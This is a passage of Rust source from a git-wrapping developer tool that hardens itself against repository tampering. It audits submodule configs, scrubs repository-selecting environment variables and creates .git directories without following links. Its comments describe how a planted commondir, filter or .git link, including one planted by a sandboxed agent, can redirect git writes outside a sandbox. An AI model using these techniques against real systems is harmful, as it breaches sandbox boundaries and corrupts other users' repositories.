            }
        }
    }

    /// Judge the submodule checked out at `sub` through its `.git`, adding its own `modules/` to
    /// `homes` when its git directory is here; whether to read its `.gitmodules` in turn.
    fn follow(&mut self, sub: &Path, homes: &mut Vec<PathBuf>) -> bool {
        let link = sub.join(".git");
        let meta = match fs::symlink_metadata(&link) {
            Ok(m) => m,
            Err(e) if e.kind() == std::io::ErrorKind::NotFound => return false,
            Err(e) => {
                self.out
                    .push(format!("{} cannot be read: {e}", link.display()));
                return false;
            }
        };
        if meta.file_type().is_symlink() {
            self.out.push(format!("{} is a symlink", link.display()));
            return false;
        }
        if meta.is_dir() {
            // Not absorbed: the submodule's git directory is here, in the checkout.
            self.judge(&link);
            let modules = link.join("modules");
            self.walk(&modules);
            homes.push(fs::canonicalize(&modules).unwrap_or(modules));
            return true;
        }
        let text = match fs::read_to_string(&link) {
            Ok(text) => text,
            Err(e) => {
                self.out
                    .push(format!("{} cannot be read: {e}", link.display()));
                return false;
            }
        };
        let Some(target) = text.trim().strip_prefix("gitdir:") else {
            self.out
                .push(format!("{} is not a gitdir link", link.display()));
            return false;
        };
        let target = sub.join(target.trim());
        let resolved = fs::canonicalize(&target).unwrap_or(target);
        if !homes.iter().any(|h| resolved.starts_with(h)) {
            self.out.push(format!(
                "{} points at {}, outside this repository's own modules",
                link.display(),
                resolved.display()
            ));
            return false;
        }
        // Inside a home, but maybe not where the walk looks (`modules/<a>/<b>` under a git directory
        // `modules/<a>`): judged here if the walk did not reach it.
        if self.judge(&resolved) {
            self.walk(&resolved.join("modules"));
        }
        true
    }
}

fn judge_module(dir: &Path, gitdir: &Path, top: &Path, common: &Path, out: &mut Vec<String>) {
    // A `commondir` sends git to another directory's config and hooks — measured on git 2.51.1, a
    // clean filter planted there ran on `git -C sub add` — so this directory's own `config` would
    // be the wrong one to judge. [`check_layout`] refuses the same redirect for a repository jkb
    // runs git in; a submodule's git directory never has one (review round 6).
    let redirect = gitdir.join("commondir");
    if fs::symlink_metadata(&redirect).is_ok() {
        let to = fs::read_to_string(&redirect).unwrap_or_default();
        out.push(format!(
            "{} redirects its config and hooks to `{}`",
            redirect.display(),
            to.trim()
        ));
        return;
    }
    let cfg = gitdir.join("config");
    match fs::symlink_metadata(&cfg) {
        Ok(m) if m.file_type().is_symlink() => {
            out.push(format!("{} is a symlink", cfg.display()));
            return;
        }
        Ok(_) => {}
        Err(_) => return,
    }
    let file = cfg.to_string_lossy().into_owned();
    let Ok(o) = git_in(dir, &["config", "--file", &file, "--list", "-z"]).output() else {
        return;
    };
    if !o.status.success() {
        out.push(format!("git cannot read the submodule config {file}"));
        return;
    }
    for entry in String::from_utf8_lossy(&o.stdout).split('\0') {
        let (key, value) = entry.split_once('\n').unwrap_or((entry, ""));
        if key.is_empty() {
            continue;
        }
        if key == "core.worktree" {
            if !inside(&gitdir.join(value), top, common) {
                out.push(format!(
                    "{file} points core.worktree outside the superproject"
                ));
            }
        } else if !config_key_allowed(key) {
            out.push(format!("{file} sets `{key}`"));
        }
    }
}

/// Whether `path` is inside the superproject's tree `top` and not inside its git directory — through
/// symlinks where the path exists (a symlink at a submodule's path is the container's to plant), and
/// lexically where it does not yet.
fn inside(path: &Path, top: &Path, common: &Path) -> bool {
    let resolved = fs::canonicalize(path).unwrap_or_else(|_| {
        let mut at = PathBuf::new();
        for c in path.components() {
            match c {
                std::path::Component::ParentDir => {
                    at.pop();
                }
                std::path::Component::CurDir => {}
                other => at.push(other),
            }
        }
        at
    });
    resolved.starts_with(top) && resolved != top && !resolved.starts_with(common)
}

/// The paths `checkout`'s `.gitmodules` names, relative to it.
fn submodule_paths(dir: &Path, checkout: &Path) -> Vec<String> {
    let gitmodules = checkout.join(".gitmodules");
    if !gitmodules.is_file() {
        return Vec::new();
    }
    let file = gitmodules.to_string_lossy().into_owned();
    let Ok(o) = git_in(
        dir,
        &[
            "config",
            "--file",
            &file,
            "-z",
            "--get-regexp",
            r"^submodule\..*\.path$",
        ],
    )
    .output() else {
        return Vec::new();
    };
    String::from_utf8_lossy(&o.stdout)
        .split('\0')
        .filter_map(|entry| entry.split_once('\n').map(|(_, rel)| rel.to_owned()))
        .collect()
}

/// Remove the environment variables that select a repository, so the working directory decides
/// which one.
///
/// The rule lives here rather than at each call site, because it has three of them in three
/// modules: this module's git spawns, [`crate::pr`]'s `gh` (which resolves the repository
/// through git exactly as git does, so a leak makes it ask GitHub about somebody else's pull
/// requests — and `close-merged` then closes tasks on that answer), and [`crate::session`]'s
/// gate runner (whose verdict decides a landing). Anything else that shells out to a
/// repository-aware tool belongs here too.
///
/// Everything that names a repository or a PART of one — six variables, not the three this
/// sentence claimed until round 28, when `jkb task work` was measured rewriting a foreign
/// repository's index through an inherited `GIT_INDEX_FILE`. `GIT_CONFIG_COUNT`/`GIT_CONFIG_PARAMETERS` inject
/// configuration and are deliberately left alone: this project's own dev container carries
/// `safe.directory` grants in them, and stripping those makes git refuse the checkout.
pub(crate) fn scrub_repo_selection(cmd: &mut Command) -> &mut Command {
    for key in REPO_SELECTION_VARS {
        cmd.env_remove(key);
    }
    cmd
}

/// The variables [`scrub_repo_selection`] removes — and the list it ITERATES to remove them, so
/// the rule and the list cannot come to say different things.
///
/// It was three literal `env_remove` calls beside a `#[cfg(test)]` copy of the same three names,
/// which reads as a pinned list and is a mirror: a fourth variable added to the function would
/// have left every test green, since each only ever asked that the named three were gone. The
/// `cfg(test)` gate was what forced the duplication, and it bought nothing — three `&'static str`
/// in the binary is not a cost worth a second copy of a security rule.
pub(crate) const REPO_SELECTION_VARS: &[&str] = &[
    // Which repository.
    "GIT_DIR",
    "GIT_WORK_TREE",
    "GIT_COMMON_DIR",
    // ...and which PARTS of one. Added in round 28 after the reason for leaving them out was
    // measured false. The comment that kept them out said production "must not discard a
    // component a caller legitimately handed it (git exports `GIT_INDEX_FILE` to hook
    // processes)". Measured on git 2.51.1, dumping `env | grep ^GIT_` from real hooks:
    // `post-merge` — the only hook jkb installs, and the one that runs `close-merged` — is handed
    // NO component selector at all, and `pre-commit` is handed `GIT_INDEX_FILE=.git/index`,
    // RELATIVE, which is meaningless to a `git -C <other dir>` call anyway.
    //
    // The harm is not hypothetical and it is reached through a user-facing command. With
    // `GIT_INDEX_FILE=<victim>/.git/index` exported, `worktree_add`'s `git -C <proj> worktree add`
    // — `jkb task work` — rewrote the victim's index (md5 changed) and left `git status` there
    // failing with `fatal: unable to read <sha>`. That is the same corruption round 27 fixed on
    // the fixture side, reached from the product.
    "GIT_INDEX_FILE",
    "GIT_OBJECT_DIRECTORY",
    "GIT_ALTERNATE_OBJECT_DIRECTORIES",
];

/// The integration crates' fixture isolation, COMPILED INTO THIS CRATE'S TEST BUILD TOO.
///
/// `jkb-cli` is bin-only, so an integration test cannot import anything from here and this file
/// used to carry its own copy of the list — `FIXTURE_CONFIG` — with a test that parsed both out of
/// their source files and compared them. That test was deleted with the copy: it compared two
/// pieces of TEXT rather than two environments (round 24 measured a function drifting from a list
/// both copies agreed on), and its failure message said the lists "disagree", which reads as an
/// instruction to sync them — the precise edit round 25 measured as reopening the scrub hole.
///
/// One source text, three compilations, no parity to check. `tests/common/mod.rs` uses only
/// `std`, so it compiles here unchanged.
#[cfg(test)]
#[path = "../tests/common/mod.rs"]
pub(crate) mod fixture_env;

/// The fixture's no-real-container pin names the SAME variable production reads.
///
/// Both sides were literals compared to nothing: rename [`crate::transcripts::CONTAINER_NAME_VAR`]
/// and `dev_container_name()`'s own test follows the constant, `assert_jkb_isolated` compares the
/// stale literal it set itself against the stale literal it expects, and `check-config.sh` compares
/// only the default VALUE — so every guard stays green while `cargo test` goes back to
/// `docker exec`-ing the sweep into the container the developer is working in. This file is where
/// the two spellings meet, because the fixture module is compiled into this build.
#[cfg(test)]
#[test]
fn the_fixture_pins_the_variable_production_actually_reads() {
    assert_eq!(
        fixture_env::NO_REAL_CONTAINER.0,
        crate::transcripts::CONTAINER_NAME_VAR,
        "the fixture must name the variable the reaper resolves its target from, \
         or `cargo test` archives the developer's own transcripts"
    );
}

/// The oracle for [`scrub_repo_selection`], written down rather than computed.
///
/// A LITERAL on purpose, and never [`REPO_SELECTION_VARS`]. Production iterates that list, so an
/// assertion that also read it would shrink with it: measured in round 25, deleting
/// `"GIT_WORK_TREE"` from the list left 260 tests passing while every `git` and `gh` spawn in the
/// crate inherited an exported one. That is the whole reason a test's expected value is a thing
/// somebody wrote down — two artifacts, one production and one test, never the same source.
///
/// Round 24 had the opposite defect and the fix for it created this one: the applying function
/// restated the names instead of iterating them, so it could quietly scrub MORE than the list
/// said. Both directions are now closed, by iterating on the production side and comparing for
/// EQUALITY here — a name added to the list forces an edit next to this paragraph, which is where
/// the reason lives.
#[cfg(test)]
const EXPECT_SELECTION_REMOVED: &[&str] = &[
    "GIT_DIR",
    "GIT_WORK_TREE",
    "GIT_COMMON_DIR",
    "GIT_INDEX_FILE",
    "GIT_OBJECT_DIRECTORY",
    "GIT_ALTERNATE_OBJECT_DIRECTORIES",
];

/// Assert that `cmd` removes EXACTLY the repository selectors, plus `also` where a tool has its
/// own (`gh` names a repository outright through `GH_REPO`).
///
/// Equality, not a superset. A superset check cannot see a list that grew, and "it scrubs at
/// least these" is how a blanket sweep gets in — `config_injection_is_left_alone` names the two
/// variables this deliberately does NOT remove, and that test would have gone on passing beside a
/// removal of them.
#[cfg(test)]
pub(crate) fn assert_scrubbed(what: &str, cmd: &Command, also: &[&str]) {
    let mut removed: Vec<String> = cmd
        .get_envs()
        .filter(|(_, v)| v.is_none())
        .map(|(k, _)| k.to_string_lossy().into_owned())
        .collect();
    let mut want: Vec<String> = EXPECT_SELECTION_REMOVED
        .iter()
        .chain(also)
        .map(|s| (*s).to_owned())
        .collect();
    removed.sort();
    want.sort();
    assert_eq!(
        removed, want,
        "{what}: the removed set must be exactly the repository selectors. A missing one outranks \
         the working directory and points the tool at another repository; an extra one is a \
         blanket sweep, which this crate refuses deliberately (see \
         `config_injection_is_left_alone`). Do not reconcile this by editing the list it is \
         checked against — that is the edit measured to reopen the hole."
    );
}

/// Blank every comment and string literal, so a source-scanning test sees code and not text.
///
/// **There is a second Rust scanner in this crate** — `commands::tests::string_literals`, which
/// EXTRACTS literals rather than blanking them, for a check about what the binary prints. They
/// are not one function today, and that is a known cost rather than an oversight: unifying them
/// means rewriting a passing check in a file this change does not otherwise touch. Two scanners
/// that must both be right about Rust's syntax is exactly the drift shape this project warns
/// about, so it is written down here. (Noted while doing this: `string_literals` does NOT handle
/// raw strings, so `r#"…"#` fragments for it — harmless for its purpose, and the reason this
/// one does handle them is that a raw string mentioning `Command::new(` would otherwise be
/// reported as an unscrubbed spawn.)
///
/// Returns `src` with every comment and string literal blanked to spaces, newlines preserved so
/// line numbers survive. Handles line and (nested) block comments, ordinary strings with escapes
/// and line continuations, raw strings (`r"…"`, `r#"…"#`, `br#"…"#`), and char literals — a char
/// literal may hold a quote (`'"'`) while a lifetime never closes, so the latter falls through
/// as ordinary text.
///
/// It exists because a scan of raw LINES cannot see a spawn whose call is split by rustfmt:
///
/// ```ignore
/// let mut c = Command::new(
///     "git",
/// );
/// ```
///
/// Measured — that form evaded the spawn guard below, while a block comment and a closure did
/// not. Matching code rather than text also retires the guard's previous special cases (skip
/// lines starting with `//`, skip lines containing an escaped quote), which existed only to stop
/// the guard's own source from matching itself.
#[cfg(test)]
pub(crate) fn code_only(src: &str) -> String {
    let chars: Vec<char> = src.chars().collect();
    let mut out: Vec<char> = vec![' '; chars.len()];
    let mut at = 0usize;
    while at < chars.len() {
        // A raw string first: its body may contain anything, quotes and `*/` included.
        if let Some(end) = lex::raw_string_end(&chars, at) {
            lex::blank_span(&chars, &mut out, at, end);
            at = end;
            continue;
        }
        let end = match chars[at] {
            '/' if chars.get(at + 1) == Some(&'/') => lex::line_comment_end(&chars, at),
            '/' if chars.get(at + 1) == Some(&'*') => lex::block_comment_end(&chars, at),
            '"' => lex::string_end(&chars, at),
            '\'' => {
                // A quote that opens a LIFETIME, not a literal, is ordinary code.
                let Some(end) = lex::char_literal_end(&chars, at) else {
                    out[at] = chars[at];
                    at += 1;
                    continue;
                };
                end
            }
            ch => {
                out[at] = ch;
                at += 1;
                continue;
            }
        };
        lex::blank_span(&chars, &mut out, at, end);
        at = end;
    }
    out.into_iter().collect()
}

#[cfg(test)]
mod lex {
    //! `code_only`'s scanners, one per literal form. Split out of a single 107-line function
    //! that clippy refused on both length and six single-character bindings at once; each half
    //! is now named after the thing it skips, and the index arithmetic that made the short
    //! names tempting is confined to one scanner apiece.

    /// Blank `src[from..to]` in `out`, keeping newlines so every line number is preserved.
    pub(super) fn blank_span(src: &[char], out: &mut [char], from: usize, to: usize) {
        for k in from..to.min(src.len()) {
            if src[k] == '\n' {
                out[k] = '\n';
            }
        }
    }

    /// If a raw string (`r"…"`, `r#"…"#`, `br#"…"#`) opens at `start`, the index just past its
    /// close — or past the end of input when it never closes, which is what the single-pass
    /// scanner did before and keeps an unterminated literal from being re-scanned as code.
    ///
    /// `starts_token` is why an `r` inside an identifier (`var"` never happens, but `for r#x`
    /// and `let br = …` do) is not read as a literal opener.
    pub(super) fn raw_string_end(src: &[char], start: usize) -> Option<usize> {
        let mut open = start;
        if src[open] == 'b' {
            open += 1;
        }
        if src.get(open) != Some(&'r') {
            return None;
        }
        let mut hashes = 0usize;
        let mut probe = open + 1;
        while src.get(probe) == Some(&'#') {
            hashes += 1;
            probe += 1;
        }
        let starts_token =
            start == 0 || !(src[start - 1].is_alphanumeric() || src[start - 1] == '_');
        if src.get(probe) != Some(&'"') || !starts_token {
            return None;
        }
        let mut pos = probe + 1;
        while pos < src.len() {
            if src[pos] == '"' {
                let mut seen = 0usize;
                let mut after = pos + 1;
                while seen < hashes && src.get(after) == Some(&'#') {
                    seen += 1;
                    after += 1;
                }
                if seen == hashes {
                    return Some(after);
                }
            }
            pos += 1;
        }
        Some(src.len())
    }

    /// The index just past the block comment opening at `start`, honouring nesting.
    pub(super) fn block_comment_end(src: &[char], start: usize) -> usize {
        let mut depth = 1usize;
        let mut pos = start + 2;
        while pos < src.len() && depth > 0 {
            if src[pos] == '/' && src.get(pos + 1) == Some(&'*') {
                depth += 1;
                pos += 2;
            } else if src[pos] == '*' && src.get(pos + 1) == Some(&'/') {
                depth -= 1;
                pos += 2;
            } else {
                pos += 1;
            }
        }
        pos
    }

    /// The index just past the line comment opening at `start` (its newline is not consumed).
    pub(super) fn line_comment_end(src: &[char], start: usize) -> usize {
        let mut pos = start;
        while pos < src.len() && src[pos] != '\n' {
            pos += 1;
        }
        pos
    }

    /// The index just past the ordinary string literal opening at `start`.
    pub(super) fn string_end(src: &[char], start: usize) -> usize {
        let mut pos = start + 1;
        while pos < src.len() {
            if src[pos] == '\\' {
                pos += 2;
                continue;
            }
            if src[pos] == '"' {
                pos += 1;
                break;
            }
            pos += 1;
        }
        pos
    }

    /// The index just past a char literal opening at `start`, or `None` when the quote opens a
    /// LIFETIME instead — `'a` never closes, so it has to fall through as ordinary text while
    /// `'"'` must not.
    pub(super) fn char_literal_end(src: &[char], start: usize) -> Option<usize> {
        let close = start + 2 + usize::from(src.get(start + 1) == Some(&'\\'));
        (src.get(close) == Some(&'\'')).then_some(close + 1)
    }
}

/// Run `git` in `dir`, returning trimmed stdout. `Ok(None)` when git exits non-zero — the
/// common "this ref does not exist" case, which is a fact rather than a failure.
fn git(dir: &Path, args: &[&str]) -> Result<Option<String>> {
    git_by(git_cmd, dir, args)
}

/// [`git`], with the command built by `build`.
fn git_by(build: GitBuild, dir: &Path, args: &[&str]) -> Result<Option<String>> {
    checked(dir, args)?;
    let out = build(dir, args)
        .output()
        .with_context(|| format!("running `git {}`", args.join(" ")))?;
    if !out.status.success() {
        return Ok(None);
    }
    Ok(Some(String::from_utf8_lossy(&out.stdout).trim().to_owned()))
}

/// `git init` a NEW repository at `dir`, an empty directory the caller just created (`jkb onboard
/// new`): the default branch is the operator's own `init.defaultBranch`, no remote is added and
/// nothing is committed. With [`git_cmd`]'s neutralizers, hooks off. Not through [`checked`]: the
/// directory is not a repository until this runs, it is ours, and it holds no submodule or config
/// for the audit to judge — the same reasoning as the tree pin's throwaway repository.
///
/// # Errors
/// `git` cannot be run, or refuses.
pub fn init_new(dir: &Path) -> Result<()> {
    let out = git_cmd(dir, &["init", "-q"])
        .output()
        .with_context(|| format!("running `git init` in {}", dir.display()))?;
    anyhow::ensure!(
        out.status.success(),
        "`git init` failed: {}",
        String::from_utf8_lossy(&out.stderr).trim()
    );
    Ok(())
}

/// A NEW repository's git directory, `<dir>/.git`, which jkb made itself and holds open: the land
/// runner's rehearsal repository (`exec_cli::land_runner::rehearsal`), which a process OUTSIDE the
/// agent sandbox writes in `~/repos`, a directory the agent can write.
///
/// **Why no `git init`.** git finds its directory by path, and follows what it finds there: a `.git`
/// FILE (`gitdir: <elsewhere>`), a symlink, or a directory whose `commondir` names another
/// repository. An agent that plants one at `<dir>/.git` once `dir` exists had `git init` re-initialize
/// the repository it named and `fast-import` write `refs/heads/staging` into it (review, reproduced
/// with git 2.51.1) — a ref written by the runner into any repository its uid can write, including
/// those outside the agent sandbox. So [`NewGitDir::make`] creates `.git` with `mkdirat` in the
/// repository's directory as the caller holds it open (never by its path, which the agent can point
/// elsewhere with a link once the directory exists), which follows no link and fails on anything
/// already there, opens it without following a link, refuses it unless it is empty and this uid's,
/// and writes git's skeleton (`HEAD`, `config`, `objects/`, `refs/heads/`) through that descriptor: no
/// step resolves the directory or `.git` by path.
///
/// **No git runs here.** The commits come in through the land runner's REPO jail
/// (`jkb_land::git::RepoOp::FastImport`, over `RepoFd::rehearsal`), which binds this repository
/// alone, so a link planted in it names nothing the jail can reach; that op sets no ref, and
/// [`NewGitDir::set_ref`] writes each branch through the `refs/heads` descriptor made here, with
/// `O_EXCL`, so a link or a hard link planted at a ref's name is refused, never written through.
pub(crate) struct NewGitDir {
    git_dir: PathBuf,
    /// `refs/heads`, as made and held open: where [`NewGitDir::set_ref`] writes.
    heads: std::os::fd::OwnedFd,
}

impl NewGitDir {
    /// Make `.git` in `dir`, the descriptor of an empty directory the caller just created and holds
    /// open (`shown` is its path, for messages alone), with HEAD on the unborn branch `head`. Every
    /// step is relative to `dir`: its path is never resolved again, so a link put at that path once
    /// the caller opened it names nothing written here.
    ///
    /// # Errors
    /// Anything is already at `.git`, what was made there is not an empty directory of this uid's, or
    /// a write fails.
    pub(crate) fn make(dir: std::os::fd::BorrowedFd<'_>, shown: &Path, head: &str) -> Result<Self> {
        use rustix::fs::{fstat, mkdirat, openat, Mode, OFlags};
        use std::io::Write as _;
        valid_ref(head)?;
        let git_dir = shown.join(".git");
        mkdirat(dir, ".git", Mode::from_raw_mode(0o755)).map_err(|e| {
            if e == rustix::io::Errno::EXIST {
                anyhow::anyhow!(
                    "{} already exists, and nothing but this made {}: refusing to let git follow \
                     what was put there",
                    git_dir.display(),
                    shown.display()
                )
            } else {
                anyhow::Error::new(e).context(format!("making {}", git_dir.display()))
            }
        })?;
        let dir_flags = OFlags::RDONLY | OFlags::DIRECTORY | OFlags::NOFOLLOW | OFlags::CLOEXEC;
        let fd = openat(dir, ".git", dir_flags, Mode::empty()).with_context(|| {
            format!(
                "opening {} without following a link (something replaced it)",
                git_dir.display()
            )
        })?;
        let st = fstat(&fd).with_context(|| format!("reading {}", git_dir.display()))?;
        anyhow::ensure!(
            st.st_uid == rustix::process::getuid().as_raw(),
            "{} is not this user's: something replaced it",
            git_dir.display()
        );
        let occupied = rustix::fs::Dir::read_from(&fd)
            .with_context(|| format!("listing {}", git_dir.display()))?
            .filter_map(Result::ok)
            .any(|e| !matches!(e.file_name().to_bytes(), b"." | b".."));
        anyhow::ensure!(
            !occupied,
            "{} is not the empty directory this made: something replaced it",
            git_dir.display()
        );
        let mkdir = |at: &std::os::fd::OwnedFd, name: &str| -> Result<std::os::fd::OwnedFd> {
            mkdirat(at, name, Mode::from_raw_mode(0o755))
                .with_context(|| format!("making {name} in {}", git_dir.display()))?;
            openat(at, name, dir_flags, Mode::empty())
                .with_context(|| format!("opening {name} in {}", git_dir.display()))
        };
        drop(mkdir(&fd, "objects")?);
        let refs = mkdir(&fd, "refs")?;
        let heads = mkdir(&refs, "heads")?;
        drop(mkdir(&refs, "tags")?);
        for (name, body) in [
            ("HEAD", format!("ref: refs/heads/{head}\n")),
            (
                "config",
                "[core]\n\trepositoryformatversion = 0\n\tfilemode = true\n\tbare = false\n"
                    .to_owned(),
            ),
        ] {
            let f = openat(
                &fd,
                name,
                OFlags::WRONLY | OFlags::CREATE | OFlags::EXCL | OFlags::NOFOLLOW | OFlags::CLOEXEC,
                Mode::from_raw_mode(0o644),
            )
            .with_context(|| format!("making {name} in {}", git_dir.display()))?;
            std::fs::File::from(f)
                .write_all(body.as_bytes())
                .with_context(|| format!("writing {name} in {}", git_dir.display()))?;
        }
        Ok(Self { git_dir, heads })
    }

    /// Create `refs/heads/<branch>` at `oid` (40 or 64 hex digits), through the `refs/heads`
    /// descriptor [`NewGitDir::make`] made: `O_CREAT | O_EXCL | O_NOFOLLOW`, so anything already at
    /// that name — a file, a symlink, a hard link to another repository's file — is refused, and
    /// nothing is written through it.
    ///
    /// # Errors
    /// `branch` is not a plain one-component branch name, `oid` is not an object id, something is
    /// already at the name, or the write fails.
    pub(crate) fn set_ref(&self, branch: &str, oid: &str) -> Result<()> {
        use rustix::fs::{openat, Mode, OFlags};
        use std::io::Write as _;
        valid_ref(branch)?;
        anyhow::ensure!(
            !branch.contains('/'),
            "`{branch}` is not one path component: the rehearsal's branches are plain names"
        );
        anyhow::ensure!(
            (oid.len() == 40 || oid.len() == 64)
                && oid.bytes().all(|b| matches!(b, b'0'..=b'9' | b'a'..=b'f')),
            "`{oid}` is not an object id"
        );
        let f = openat(
            &self.heads,
            branch,
            OFlags::WRONLY | OFlags::CREATE | OFlags::EXCL | OFlags::NOFOLLOW | OFlags::CLOEXEC,
            Mode::from_raw_mode(0o644),
        )
        .with_context(|| {
            format!(
                "making refs/heads/{branch} in {} (something is already at its name)",
                self.git_dir.display()
            )
        })?;
        std::fs::File::from(f)
            .write_all(format!("{oid}\n").as_bytes())
            .with_context(|| format!("writing refs/heads/{branch} in {}", self.git_dir.display()))
    }
}

/// Whether the repository containing `dir` has a remote called `name` (one with a URL).
///
/// # Errors
/// Returns an error if `git` cannot be executed.
pub fn has_remote(dir: &Path, name: &str) -> Result<bool> {
    valid_ref(name)?;
    Ok(
        git(dir, &["config", "--get", &format!("remote.{name}.url")])?
            .is_some_and(|url| !url.is_empty()),
    )
}

/// The URL of remote `name`, if it has one.
///
/// # Errors
/// Returns an error if `git` cannot be executed.
pub fn remote_url(dir: &Path, name: &str) -> Result<Option<String>> {
    valid_ref(name)?;
    Ok(git(dir, &["config", "--get", &format!("remote.{name}.url")])?.filter(|s| !s.is_empty()))
}

/// The paths changed between commits `a` and `b` (`git diff --name-only --no-renames`), or `None`
/// when git cannot answer (an object it does not have).
///
/// # Errors
/// Returns an error if `git` cannot be executed.
pub fn changed_paths(dir: &Path, a: &str, b: &str) -> Result<Option<Vec<String>>> {
    changed_paths_by(git_cmd, dir, a, b)
}

/// [`changed_paths`], with the command built by `build`.
fn changed_paths_by(build: GitBuild, dir: &Path, a: &str, b: &str) -> Result<Option<Vec<String>>> {
    valid_ref(a)?;
    valid_ref(b)?;
    Ok(git_by(
        build,
        dir,
        &["diff", "--name-only", "--no-renames", a, b, "--"],
    )?
    .map(|out| {
        out.lines()
            .filter(|l| !l.is_empty())
            .map(str::to_owned)
            .collect()
    }))
}

/// The repository root containing `dir`, or `None` if it is not inside a work tree.
///
/// # Errors
/// Returns an error if `git` cannot be executed at all.
pub fn root(dir: &Path) -> Result<Option<PathBuf>> {
    Ok(git(dir, &["rev-parse", "--show-toplevel"])?
        .filter(|s| !s.is_empty())
        .map(PathBuf::from))
}

/// The **main** working copy's root, even when `dir` is inside a linked worktree.
///
/// [`root`] answers "which checkout am I in", which is the wrong question for anything that
/// belongs to the repository as a whole: session worktrees and archives all live under
/// the main copy's `.jkb/`, or a session that ran `jkb` from inside another session would
/// nest its own `.jkb/work` inside a checkout.
///
/// # Errors
/// Returns an error if `git` cannot be executed.
pub fn main_root(dir: &Path) -> Result<Option<PathBuf>> {
    let Some(here) = root(dir)? else {
        return Ok(None);
    };
    // `--path-format=absolute` needs git 2.31; without it the answer would be relative to
    // git's cwd, which is not `here` when `dir` is a subdirectory. Falling back to this
    // checkout is right for the overwhelmingly common case of not being in a worktree.
    let Some((git_dir, common)) = git_dirs(dir)? else {
        return Ok(Some(here));
    };
    Ok(Some(main_checkout(&here, &git_dir, &common)))
}

/// The main checkout of the repository whose checkout `here` has `git_dir` and `common` — RESOLVED
/// FROM GIT, not read off the common directory's parent, which is the checkout only when the git
/// directory is its `.git`. A repository made with `--separate-git-dir` keeps it elsewhere, and
/// there the parent is wherever that lives: every session there was refused as redirected, and its
/// `.jkb` was looked for beside the git directory.
///
/// In order: `here` itself when it IS the main checkout (its git directory is the common one); a
/// session worktree's own repository, read from its path ([`session_of`]) and accepted only when
/// git says that checkout's git directory is this common one; else the common directory's parent.
/// The session rule comes FIRST because a separate git directory may itself be named `.git`
/// (`--separate-git-dir /srv/store/proj/.git`), and then its parent is not the checkout: asked
/// first, the "parent of a `.git`" shortcut resolved such a repository's sessions to
/// `/srv/store/proj`, and looked for `.jkb`, the sessions and the exclude there. For an ordinary
/// repository the session rule costs no git process (its `.git` is a directory). A linked worktree
/// outside the session roots cannot be placed in a separate-git-dir repository at all: git records
/// no path for the main checkout there (measured on git 2.51.1, `git worktree list` names the git
/// directory itself).
fn main_checkout(here: &Path, git_dir: &Path, common: &Path) -> PathBuf {
    if git_dir == common {
        return here.to_path_buf();
    }
    if let Some((main, _)) = session_of(&fs::canonicalize(here).unwrap_or_else(|_| here.into())) {
        let ours = main_git_dir_with(&main, &plain_run)
            .is_some_and(|g| g == common || fs::canonicalize(common).is_ok_and(|c| c == g));
        if ours {
            return main;
        }
    }
    common
        .parent()
        .map_or_else(|| here.to_path_buf(), Path::to_path_buf)
}

/// The repo's short name — the basename of its root. This is the `repo=` tag value and
/// mirrors the `repos/<repo>` / `tasks/<repo>` namespace key (design D26/D32).
///
/// # Errors
/// Returns an error if `git` cannot be executed.
pub fn key(dir: &Path) -> Result<Option<String>> {
    Ok(root(dir)?.and_then(|r| {
        r.file_name()
            .map(|n| n.to_string_lossy().into_owned())
            .filter(|n| !n.is_empty())
    }))
}

/// The currently checked-out branch, or `None` when detached.
///
/// # Errors
/// Returns an error if `git` cannot be executed.
pub fn current_branch(dir: &Path) -> Result<Option<String>> {
    Ok(git(dir, &["symbolic-ref", "--quiet", "--short", "HEAD"])?.filter(|s| !s.is_empty()))
}

/// The repo's trunk branch: whatever `origin/HEAD` points at, else the first of
/// [`DEFAULT_TRUNKS`] that exists.
///
/// Asking the remote first matters for the "works across a variety of repos" case — a repo
/// whose default is `master` or `develop` must not be silently measured against a `main`
/// that does not exist, because "no such ref" and "nothing merged" would look identical.
///
/// **Whatever comes back resolves here.** `origin/HEAD` is a symbolic ref and can dangle — the
/// remote's default branch renamed, or `origin/main` pruned — and it was the one arm that took its
/// answer on trust while the fallback arm verified. A trunk that does not resolve used to make
/// `ahead_count` quietly answer zero; it now refuses, which turned `jkb staging ls` from a listing
/// into a hard error in exactly that repo. Callers are entitled to assume this ref works.
///
/// # Errors
/// Returns an error if `git` cannot be executed.
pub fn trunk(dir: &Path) -> Result<Option<String>> {
    // `origin/HEAD` -> `origin/main`; take the part after the remote name.
    if let Some(sym) = git(
        dir,
        &[
            "symbolic-ref",
            "--quiet",
            "--short",
            "refs/remotes/origin/HEAD",
        ],
    )? {
        if let Some((_, branch)) = sym.split_once('/') {
            let reference = format!("origin/{branch}");
            if !branch.is_empty() && exists(dir, &reference)? {
                return Ok(Some(reference));
            }
        }
    }
    first_default_trunk(dir)
}

/// The first of [`DEFAULT_TRUNKS`] that exists here, its `origin/` copy before the local branch:
/// [`trunk`]'s answer when `origin/HEAD` gives none.
fn first_default_trunk(dir: &Path) -> Result<Option<String>> {
    for candidate in DEFAULT_TRUNKS {
        for reference in [format!("origin/{candidate}"), (*candidate).to_owned()] {
            if exists(dir, &reference)? {
                return Ok(Some(reference));
            }
        }
    }
    Ok(None)
}

/// The repo's trunk where it must not be a **staging branch**: [`trunk`] unless what
/// `origin/HEAD` names is one, else the first of [`DEFAULT_TRUNKS`] that exists here.
///
/// `origin/HEAD` is a property of the checkout, not of the repository. A clone made from a
/// worktree, or a `git remote set-head` run once by hand, leaves it naming whatever branch was
/// checked out there, a staging branch as easily as `main`, and [`trunk`] takes it on trust (it
/// verifies only that the ref resolves). A caller that judges what has *landed* — `jkb task
/// reconcile` — measured against a staging branch and proposed half the landed tasks it should
/// have.
///
/// So the branch `origin/HEAD` names is taken unless jkb knows it is **not** a trunk: one of
/// [`DEFAULT_TRUNKS`] is always taken, and any other is taken unless `is_staging` says it is a
/// staging branch. Requiring a default *name* instead refused every repository whose default is
/// `production` or `release`, with `origin/HEAD` already naming it, so no remedy could help.
/// `is_staging` is asked only when `origin/HEAD` names a branch outside [`DEFAULT_TRUNKS`], and a
/// failed answer counts as "may be": the branch is passed over, never judged against unproven.
///
/// # Errors
/// Returns an error if `git` cannot be executed, or if no trunk is left: `origin/HEAD` names a
/// staging branch (or one `is_staging` could not clear) or nothing, and none of
/// [`DEFAULT_TRUNKS`] exists here. The error says which case it is and the remedy for that case.
pub fn default_trunk(dir: &Path, is_staging: impl FnOnce(&str) -> Result<bool>) -> Result<String> {
    let head = trunk(dir)?;
    let mut passed_over = None;
    if let Some(t) = head {
        let name = t.strip_prefix("origin/").unwrap_or(&t);
        if jkb_types::is_default_trunk(name) {
